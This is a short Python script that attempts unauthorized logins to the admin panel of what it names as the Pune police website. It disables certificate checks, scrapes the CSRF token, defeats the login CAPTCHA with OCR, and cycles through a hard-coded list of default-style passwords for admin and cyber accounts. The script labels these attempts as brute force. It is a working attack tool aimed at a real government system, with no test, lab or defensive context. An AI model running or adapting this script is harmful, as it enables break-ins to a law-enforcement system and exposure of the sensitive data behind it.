import requests, re, io, sys
from rapidocr_onnxruntime import RapidOCR
requests.packages.urllib3.disable_warnings()
ocr = RapidOCR()
s = requests.Session()
s.verify = False
base = "https://admin.punepolice.gov.in"

def attempt(email, password, tag):
    r = s.get(base + "/login", timeout=15)
    tok = re.search(r'name="_token" value="([^"]+)"', r.text).group(1)
    m = re.search(r'src="(https://admin\.punepolice\.gov\.in/captcha/[^"]+)"', r.text)
    cimg = s.get(m.group(1), timeout=15).content
    res, _ = ocr(cimg)
    captcha = "".join(x[1] for x in res) if res else ""
    data = {"_token": tok, "email": email, "password": password, "captcha": captcha}
    r2 = s.post(base + "/login", data=data, timeout=15, allow_redirects=True)
    flash = re.findall(r'class="(?:errors|alert[^"]*)"[^>]*>(.*?)</div>', r2.text, re.S)
    flash = [re.sub(r"<[^>]+>", "", f).strip() for f in flash if re.sub(r"<[^>]+>", "", f).strip()]
    print(f"[{tag}] {email}/{password} captcha_solved='{captcha}' -> {r2.status_code} final={r2.url} flash={flash[:2]}")
    return r2

creds = [
    ("admin@punepolice.gov.in", "admin123"),
    ("admin@punepolice.gov.in", "Admin@123"),
    ("admin@punepolice.gov.in", "password"),
    ("cyber@punepolice.gov.in", "cyber123"),
    ("admin@punepolice.gov.in", "pune@123"),
]
for e, p in creds:
    try:
        attempt(e, p, "bf")
    except Exception as ex:
        print("ERR", ex)
